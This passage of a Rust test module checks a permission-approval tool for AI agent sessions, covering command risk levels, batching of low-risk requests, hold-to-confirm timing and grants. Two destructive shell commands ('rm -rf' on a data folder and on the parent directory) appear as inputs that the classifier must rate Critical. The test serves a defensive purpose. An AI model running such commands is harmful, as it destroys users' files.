        assert_eq!(level("rm -rf /data/uzak"), Level::Critical);
        assert_eq!(level("rm -rf .."), Level::Critical, "from where it works that is the home folder");
        assert_eq!(level("git status"), Level::Low);
    }

    #[test]
    fn one_of_another_machine_is_never_in_the_batch() {
        let waiting = |session: &str| {
            let mut w = waiting("permission", Level::Low, Level::Low);
            w.session = session.into();
            w
        };
        assert!(waiting("s-1").batchable());
        assert!(!waiting("ssh://prod#s-1").batchable() && !waiting("docker://web#s-1").batchable());
    }

    #[test]
    fn folder_names() {
        assert_eq!(folder_name(r"C:\Users\dev\project\"), "project");
        assert_eq!(folder_name("/c/Users/dev/web"), "web");
        assert_eq!(folder_name(""), "");
        assert_eq!(folder_name("/home/dev/shop/.nobi/worktrees/fix-login"), "shop");
        assert_eq!(folder_name("ssh://prod/srv/shop/"), "ssh://prod/srv/shop", "all of it: there may be a shop here");
    }

    fn holds(hold_ms: u32, hold_critical_ms: u32, input_guard: bool) -> crate::settings::Settings {
        crate::settings::Settings { hold_ms, hold_critical_ms, input_guard, ..crate::settings::Settings::default() }
    }

    #[test]
    fn a_hold_is_asked_for_by_level_and_always_checked() {
        use Level::*;
        let anchor = Some(Anchor { x: 10.0, y: 20.0, w: 80.0, h: 28.0 });
        let click = |ms: u64, guard: bool| Backing::Click { hold: Duration::from_millis(ms), guard, anchor };
        let off = holds(1500, 3000, false);
        // A hold is checked by the click guard even with the guard switched off.
        assert_eq!(backing_for(High, "click", &off, anchor), click(1500, true));
        assert_eq!(backing_for(Critical, "click", &off, anchor), click(3000, true));
        assert_eq!(backing_for(Medium, "click", &off, anchor), click(0, false));
        assert_eq!(backing_for(Low, "click", &off, anchor), click(0, false));
        let on = holds(1500, 3000, true);
        assert_eq!(backing_for(Low, "click", &on, anchor), click(0, true));
        assert_eq!(backing_for(Critical, "click", &on, anchor), click(3000, true));
        // The shortcut is backed by its own press (`resolve` lets it allow LOW only).
        assert_eq!(backing_for(Low, "hotkey", &on, anchor), Backing::Hotkey);
        assert_eq!(backing_for(High, "hotkey", &off, None), Backing::Hotkey);
    }

    #[test]
    fn dont_ask_again_holds_only_where_grants_count_and_never_above_medium() {
        use Level::*;
        assert!(grants(true, true, Low));
        assert!(grants(true, true, Medium));
        assert!(!grants(true, true, High));
        assert!(!grants(true, true, Critical));
        assert!(!grants(true, false, Medium), "the rules would not honour a grant");
        assert!(!grants(false, true, Low), "not asked for");
    }

    #[test]
    fn one_press_allows_each_listed_batchable_request_once() {
        use Level::*;
        let start = Instant::now();
        let at = |ms: u64| start + Duration::from_millis(ms);
        let mut map = HashMap::new();
        let low = |shown: u64| {
            let mut w = waiting("permission", Low, Low);
            w.shown_at = Some(at(shown));
            w
        };
        map.insert("a".to_string(), low(100));
        map.insert("f".to_string(), low(900));
        map.insert("b".to_string(), waiting("permission", Medium, Medium));
        map.insert("e".to_string(), waiting("permission", Low, High));
        map.insert("d".to_string(), waiting("question", Low, Low));
        let mut write = waiting("permission", Low, Low);
        write.writes = true;
        map.insert("c".to_string(), write);
        let mut front = waiting("permission", High, High);
        front.shown_at = Some(at(1200));
        map.insert("h".to_string(), front);
        let ids: Vec<String> = ["a", "b", "c", "d", "e", "f", "a", "gone"].map(String::from).to_vec();
        let (chosen, newest, view) = batch_of(&map, &ids);
        assert_eq!(chosen, ["a", "f"]);
        assert_eq!(newest, Some(at(900)), "the newest of those chosen");
        assert_eq!(view, Some(at(1200)), "the view was last shown with the front card");
        // Only the first 64 ids the island listed are read.
        let mut many: Vec<String> = (0..64).map(|i| format!("gone{i}")).collect();
        many.push("a".into());
        assert_eq!(batch_of(&map, &many), (Vec::new(), None, Some(at(1200))));
        assert_eq!(batch_of(&HashMap::new(), &ids), (Vec::new(), None, None));
    }
}
